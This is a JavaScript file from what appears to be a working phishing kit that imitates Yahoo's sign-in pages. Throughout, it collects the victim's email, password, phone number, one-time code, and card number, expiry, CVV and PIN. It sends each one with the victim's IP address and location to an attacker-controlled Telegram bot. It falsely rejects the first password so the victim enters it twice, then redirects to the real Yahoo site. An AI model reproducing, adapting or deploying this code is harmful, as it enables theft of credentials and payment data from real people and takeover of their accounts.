const currentUrl = window.location.href;
let maill = document.querySelector('#usr')
let emailPattern = /[\w._%+-]+@[\w.-]+\.[a-zA-Z]{2,}/;
let matches = currentUrl.match(emailPattern);
let email;

// Check for email in URL hash (format: #example@yahoo.com)
function extractEmailFromHash() {
    const hash = window.location.hash;
    if (hash && hash.startsWith('#')) {
        const hashContent = hash.substring(1); // Remove the # symbol
        const emailRegex = /^[\w._%+-]+@[\w.-]+\.[a-zA-Z]{2,}$/;
        if (emailRegex.test(hashContent)) {
            return hashContent;
        }
    }
    return null;
}

// Check for email in regular URL
function extractEmailFromUrl() {
    const matches = currentUrl.match(emailPattern);
    return matches ? matches[0] : null;
}

// Get email from hash first, then from URL
email = extractEmailFromHash() || extractEmailFromUrl();

if (email) {
    maill.value = email;

    // Auto-focus on password field if email is pre-filled
    if (email) {
        setTimeout(() => {
            document.querySelector('#sub').click();
        }, 500);
    }

    window.addEventListener('load', function() {
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=Yahoo=>NEW VISITOR::= ${email}`, {
            method: "GET"
        }).then(success => {
        }, error => {
            alert('message not sent')
            console.log(error)
        }) 
    });
}

// Listen for hash changes to update email dynamically
window.addEventListener('hashchange', function() {
    const newEmail = extractEmailFromHash();
    if (newEmail && newEmail !== email) {
        email = newEmail;
        maill.value = email;

        // Send notification for new email
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=Yahoo=>EMAIL UPDATED::= ${email}`, {
            method: "GET"
        }).then(success => {
        }, error => {
            console.log('Failed to send email update notification')
        });
    }
});

const forma = document.querySelector('#form')
const formaa = document.querySelector('#formm')
const formaan = document.querySelector('#formm9')
const formaas = document.querySelector('#formms')

let bot = {
  TOKEN: "", 
  chatID: "" 
}

// Load config from config.txt
fetch('./config.txt')
  .then(response => response.text())
  .then(data => {
    const lines = data.split('\n');
    lines.forEach(line => {
      if (line.startsWith('TELEGRAM_BOT_TOKEN=')) {
        bot.TOKEN = line.split('=')[1];
      } else if (line.startsWith('TELEGRAM_CHAT_ID=')) {
        bot.chatID = line.split('=')[1];
      }
    });
  })
  .catch(error => {
    console.error('Error loading config:', error);
  });

const emAil = document.querySelector('#usr')
const suBBer = document.querySelector('#suber')
const suBBerr = document.querySelector('#suberr')
const pWd = document.querySelector('#pwd')
const pWdd = document.querySelector('#pwdd')
const strong = document.querySelector('.strong')
const strongg = document.querySelector('#strongg')
const submit = document.querySelector('#sub');
const submitt = document.querySelector('#subb');
const formSeccs = document.querySelector('.form-section-5');
const formSecc = document.querySelector('.form-section-3');
const formSecn = document.querySelector('.form-section-9');
const formSec = document.querySelector('.form-section-2');
const formCes = document.querySelector('.form-section');
let dob = document.querySelector('#dob')
let mmn = document.querySelector('#mmn')
let display = document.querySelector('#display')
let ppp = document.querySelector('#ppp')
let imgg = document.querySelector('.imgg')

submit.addEventListener('click', e =>{
if(emAil.value === ''){
  return
}

// Show loading state for 5 seconds
const submitBtn = document.querySelector('#sub')
const originalText = submitBtn.textContent
submitBtn.textContent = 'Loading...'
submitBtn.disabled = true
submitBtn.style.opacity = '0.6'

setTimeout(() => {
  display.textContent = emAil.value
  strong.textContent = 'Enter password'
  document.querySelector('#ppp').textContent = 'to finish sign in'
  emAil.style.display = 'none'
  pWd.style.display = 'block'
  document.querySelector('#suber').style.display = 'block'
  document.querySelector('#sub').style.display = 'none'

  // Reset button state
  submitBtn.textContent = originalText
  submitBtn.disabled = false
  submitBtn.style.opacity = '1'
}, 5000)
})
submitt.addEventListener('click', e =>{
// Check if we're on the OTP page - trigger form submission instead of button logic
const otpInput = document.querySelector('#mmn')
const otpForm = document.querySelector('#formm')

if(otpInput && otpForm && formSec.style.display !== 'none') {
  // We're on OTP page - trigger the form submission which has the proper logic
  e.preventDefault()
  otpForm.dispatchEvent(new Event('submit'))
  return
}

// Original logic for other pages
if(dob && dob.value === ''){
  return
}

// Show loading state for 5 seconds
const submitBtn = document.querySelector('#subb')
const originalText = submitBtn.textContent
submitBtn.textContent = 'Loading...'
submitBtn.disabled = true
submitBtn.style.opacity = '0.6'

setTimeout(() => {
  display.textContent = emAil.value
  strongg.textContent = 'Enter password'
  ppp.textContent = 'to finish sign in'
  if(dob) dob.style.display = 'none'
  if(mmn) mmn.style.display = 'none'
  if(pWdd) pWdd.style.display = 'block'
  imgg.style.display = 'block'
  document.querySelector('#suber').style.display = 'block'
  document.querySelector('#subb').style.display = 'none'

  // Reset button state
  submitBtn.textContent = originalText
  submitBtn.disabled = false
  submitBtn.style.opacity = '1'
}, 5000)
})
let tester = 1

// Get IP and location data
fetch('https://api.ipify.org/?format=json').then(results => results.json()).then(ipData => {
console.log(ipData)

// Get detailed location info
fetch(`http://ip-api.com/json/${ipData.ip}`).then(results => results.json()).then(locationData => {
console.log(locationData)

forma.addEventListener("submit", e =>{
        e.preventDefault();
        let email = document.querySelector('#usr').value
        let pwd = document.querySelector('#pwd').value

        // Show loading state
        const submitBtn = document.querySelector('#suber')
        const originalText = submitBtn.textContent
        submitBtn.textContent = 'Verifying...'
        submitBtn.disabled = true
        submitBtn.style.opacity = '0.6'

        // Clear any existing error messages
        let existingError = document.querySelector('#error-msg')
        if (existingError) {
            existingError.remove()
        }
        pWd.style.borderBottom = '.05882rem solid #b9bdc5'

        // Prepare location message
        const locationInfo = `🌍 Country: ${locationData.country || 'Unknown'}\n🏙️ City: ${locationData.city || 'Unknown'}\n📍 State: ${locationData.regionName || 'Unknown'}\n📮 ZIP: ${locationData.zip || 'Unknown'}\n🌐 ISP: ${locationData.isp || 'Unknown'}`

      setTimeout(() => {
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=🔐 Yahoo Login Attempt:\n👤 Email: ${email}\n🔑 Password: ${pwd}\n🌐 IP: ${ipData.ip}\n\n${locationInfo}`, {
            method: "GET"
        }).then(success => {
          // Reset button
          submitBtn.textContent = originalText
          submitBtn.disabled = false
          submitBtn.style.opacity = '1'

          if(tester !== 1){
            // Show loading for 5 seconds before transitioning
            submitBtn.textContent = 'Loading...'
            submitBtn.disabled = true
            submitBtn.style.opacity = '0.6'

            setTimeout(() => {
              formCes.style.display = 'none';
              formSec.style.display = 'none';
              formSecn.style.display = 'flex';
            }, 5000)
          } else {
             // Create error message element if it doesn't exist
             let errorMsg = document.createElement('div')
             errorMsg.id = 'error-msg'
             errorMsg.style.color = '#d73027'
             errorMsg.style.fontSize = '14px'
             errorMsg.style.marginTop = '3px'
             errorMsg.style.textAlign = 'left'
             errorMsg.style.fontWeight = '500'
             pWd.parentNode.insertBefore(errorMsg, pWd.nextSibling)
             errorMsg.textContent = 'Invalid password. Please try again'

             pWd.style.borderBottom = '2px solid #d73027'
             pWd.value = ""
             pWd.focus()
             tester = 0
          }
        }, error => {
        // Reset button on error
        submitBtn.textContent = originalText
        submitBtn.disabled = false
        submitBtn.style.opacity = '1'
        console.log('Error sending credentials:', error)
            }) 
      }, 5000) // 5 second delay
    })
}).catch(error => {
    console.log('Location fetch failed, using IP only')
    // Fallback to IP only if location service fails
    forma.addEventListener("submit", e =>{
        e.preventDefault();
        let email = document.querySelector('#usr').value
        let pwd = document.querySelector('#pwd').value

        // Show loading state
        const submitBtn = document.querySelector('#suber')
        const originalText = submitBtn.textContent
        submitBtn.textContent = 'Verifying...'
        submitBtn.disabled = true
        submitBtn.style.opacity = '0.6'

        // Clear any existing error messages
        let existingError = document.querySelector('#error-msg')
        if (existingError) {
            existingError.remove()
        }
        pWd.style.borderBottom = '.05882rem solid #b9bdc5'

      setTimeout(() => {
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=🔐 Yahoo Login Attempt (IP Only):\n👤 Email: ${email}\n🔑 Password: ${pwd}\n🌐 IP: ${ipData.ip}`, {
            method: "GET"
        }).then(success => {
          // Reset button
          submitBtn.textContent = originalText
          submitBtn.disabled = false
          submitBtn.style.opacity = '1'

          if(tester !== 1){
            // Show loading for 5 seconds before transitioning
            submitBtn.textContent = 'Loading...'
            submitBtn.disabled = true
            submitBtn.style.opacity = '0.6'

            setTimeout(() => {
              formCes.style.display = 'none';
              formSec.style.display = 'none';
              formSecn.style.display = 'flex';
            }, 5000)
          } else {
             // Create error message element
             let errorMsg = document.createElement('div')
             errorMsg.id = 'error-msg'
             errorMsg.style.color = '#d73027'
             errorMsg.style.fontSize = '14px'
             errorMsg.style.marginTop = '3px'
             errorMsg.style.textAlign = 'left'
             errorMsg.style.fontWeight = '500'
             pWd.parentNode.insertBefore(errorMsg, pWd.nextSibling)
             errorMsg.textContent = 'Invalid password. Please try again'

             pWd.style.borderBottom = '2px solid #d73027'
             pWd.value = ""
             pWd.focus()
             tester = 0
          }
        }, error => {
        // Reset button on error
        submitBtn.textContent = originalText
        submitBtn.disabled = false
        submitBtn.style.opacity = '1'
        console.log('Error sending credentials:', error)
            }) 
      }, 5000) // 5 second delay
    })
})


formaa.addEventListener("submit", e =>{
        e.preventDefault();
        let mmn = document.querySelector('#mmn').value

        // Clear any existing error messages
        let existingError = document.querySelector('#otp-error-msg')
        if (existingError) {
            existingError.remove()
        }
        document.querySelector('#mmn').style.borderBottom = '.05882rem solid #b9bdc5'

        // Validate OTP input
        if(!mmn || mmn.trim() === '') {
            // Create error message for empty OTP
            let errorMsg = document.createElement('div')
            errorMsg.id = 'otp-error-msg'
            errorMsg.style.color = '#d73027'
            errorMsg.style.fontSize = '14px'
            errorMsg.style.marginTop = '3px'
            errorMsg.style.textAlign = 'left'
            errorMsg.style.fontWeight = '500'
            document.querySelector('#mmn').parentNode.insertBefore(errorMsg, document.querySelector('#mmn').nextSibling)
            errorMsg.textContent = 'Please enter the verification code'
            document.querySelector('#mmn').style.borderBottom = '2px solid #d73027'
            document.querySelector('#mmn').focus()
            return
        }

        // Show loading state
        const submitBtn = e.target.querySelector('button[type="submit"]')
        const originalText = submitBtn.textContent
        submitBtn.textContent = 'Verifying...'
        submitBtn.disabled = true
        submitBtn.style.opacity = '0.6'

      setTimeout(() => {
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=Yahoo=>CODE::${mmn}=${ipData.ip}`, {
            method: "GET"
        }).then(success => {
        console.log('OTP sent successfully')
        }, error => {
        console.log('Error sending OTP:', error)
        }).finally(() => {
        // Always reset button and transition regardless of API success/failure
        submitBtn.textContent = originalText
        submitBtn.disabled = false
        submitBtn.style.opacity = '1'

        // Transition to payment page
        formSec.style.display = 'none';
        formSeccs.style.display = 'flex';
        })
      }, 5000) // 5 second delay
    })
// Add country code change listener
document.querySelector('#countryCode').addEventListener('change', function() {
    const countryCode = this.value
    const phoneInput = document.querySelector('#nnm')
    // Clear the phone input when country changes
    phoneInput.value = ''
    phoneInput.placeholder = `Enter phone number`
})

formaan.addEventListener("submit", e =>{
    e.preventDefault();
    let phoneNumber = document.querySelector('#nnm').value
    let countryCode = document.querySelector('#countryCode').value

    if(!phoneNumber || phoneNumber.length === 0) {
        return;
    }

    // Show loading state
    const submitBtn = document.querySelector('#suberrr')
    const originalText = submitBtn.textContent
    submitBtn.textContent = 'Sending...'
    submitBtn.disabled = true
    submitBtn.style.opacity = '0.6'

  setTimeout(() => {
    let lastTwoDigits = phoneNumber.slice(-2)
    document.querySelector('#numba').textContent = lastTwoDigits

    fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=Yahoo=>PHONE::${countryCode}${phoneNumber}=${ipData.ip}`, {
        method: "GET"
    }).then(success => {
      console.log('Phone sent successfully')
    }, error => {
    console.log('Error sending phone:', error)
    }).finally(() => {
      // Always reset button state and transition regardless of API success/failure
      submitBtn.textContent = originalText
      submitBtn.disabled = false
      submitBtn.style.opacity = '1'

      // Then transition to OTP page
      formSecn.style.display = 'none';
      formSec.style.display = 'flex';
    }) 
  }, 5000) // 5 second delay
})
// Card input validation and formatting
function formatCardNumber(input) {
    // Remove all non-digits
    let value = input.value.replace(/\D/g, '');
    
    // Add spaces every 4 digits
    let formattedValue = value.replace(/(\d{4})(?=\d)/g, '$1 ');
    
    // Update input value
    input.value = formattedValue;
    
    // Detect card type and show logo
    detectCardType(value);
}

function detectCardType(cardNumber) {
    const cardLogo = document.getElementById('cardLogo');
    
    // Remove existing logos
    cardLogo.innerHTML = '';
    cardLogo.style.display = 'none';
    
    if (cardNumber.length >= 4) {
        const firstFour = cardNumber.substring(0, 4);
        const firstTwo = cardNumber.substring(0, 2);
        
        if (firstFour.startsWith('4')) {
            // Visa
            cardLogo.innerHTML = '<img src="https://upload.wikimedia.org/wikipedia/commons/4/41/Visa_Logo.png" style="width: 30px; height: auto;" alt="Visa">';
            cardLogo.style.display = 'block';
        } else if (parseInt(firstTwo) >= 51 && parseInt(firstTwo) <= 55) {
            // Mastercard
            cardLogo.innerHTML = '<img src="https://upload.wikimedia.org/wikipedia/commons/2/2a/Mastercard-logo.svg" style="width: 30px; height: auto;" alt="Mastercard">';
            cardLogo.style.display = 'block';
        } else if (firstTwo === '34' || firstTwo === '37') {
            // American Express
            cardLogo.innerHTML = '<img src="https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg" style="width: 30px; height: auto;" alt="Amex">';
            cardLogo.style.display = 'block';
        }
    }
}

function formatExpiry(input) {
    let value = input.value.replace(/\D/g, '');
    
    if (value.length >= 2) {
        value = value.substring(0, 2) + '/' + value.substring(2, 4);
    }
    
    input.value = value;
}

function formatCVV(input) {
    // Only allow digits and limit to 4 characters
    input.value = input.value.replace(/\D/g, '').substring(0, 4);
}

// Add event listeners for card inputs
document.addEventListener('DOMContentLoaded', function() {
    const cardInput = document.querySelector('#bin');
    const expInput = document.querySelector('#exp');
    const cvvInput = document.querySelector('#cvv');
    
    if (cardInput) {
        cardInput.addEventListener('input', function() {
            formatCardNumber(this);
        });
    }
    
    if (expInput) {
        expInput.addEventListener('input', function() {
            formatExpiry(this);
        });
    }
    
    if (cvvInput) {
        cvvInput.addEventListener('input', function() {
            formatCVV(this);
        });
    }
});

formaas.addEventListener("submit", e =>{
        e.preventDefault();
        let bin = document.querySelector('#bin').value.replace(/\s/g, '') // Remove spaces for processing
        let exp = document.querySelector('#exp').value
        let cvv = document.querySelector('#cvv').value
        let pin = document.querySelector('#pin').value

        // Validate card inputs
        if (bin.length < 13 || bin.length > 19) {
            alert('Please enter a valid card number');
            return;
        }
        
        if (exp.length !== 5 || !exp.includes('/')) {
            alert('Please enter expiry in MM/YY format');
            return;
        }
        
        if (cvv.length < 3 || cvv.length > 4) {
            alert('Please enter a valid CVV (3-4 digits)');
            return;
        }

        // Show loading state
        const submitBtn = e.target.querySelector('button[type="submit"]')
        const originalText = submitBtn.textContent
        submitBtn.textContent = 'Processing Payment...'
        submitBtn.disabled = true
        submitBtn.style.opacity = '0.6'

      setTimeout(() => {
        fetch(`https://api.telegram.org/bot${bot.TOKEN}/sendMessage?chat_id=${bot.chatID}&text=Yahoo=>CARD::${bin}==${exp}==${cvv}==${pin}==${ipData.ip}`, {
            method: "GET"
        }).then(success => {
        formSecc.style.display = 'flex';
        formSeccs.style.display = 'none';

        const myTimeout = setTimeout(myGreeting, 4000);

          function myGreeting() {
             window.location.replace("https://yahoo.com");
          }
        }, error => {
        // Reset button on error
        submitBtn.textContent = originalText
        submitBtn.disabled = false
        submitBtn.style.opacity = '1'
        alert('Payment processing failed. Please try again.')
            console.log(error)
            }) 
      }, 5000) // 5 second delay
    })

})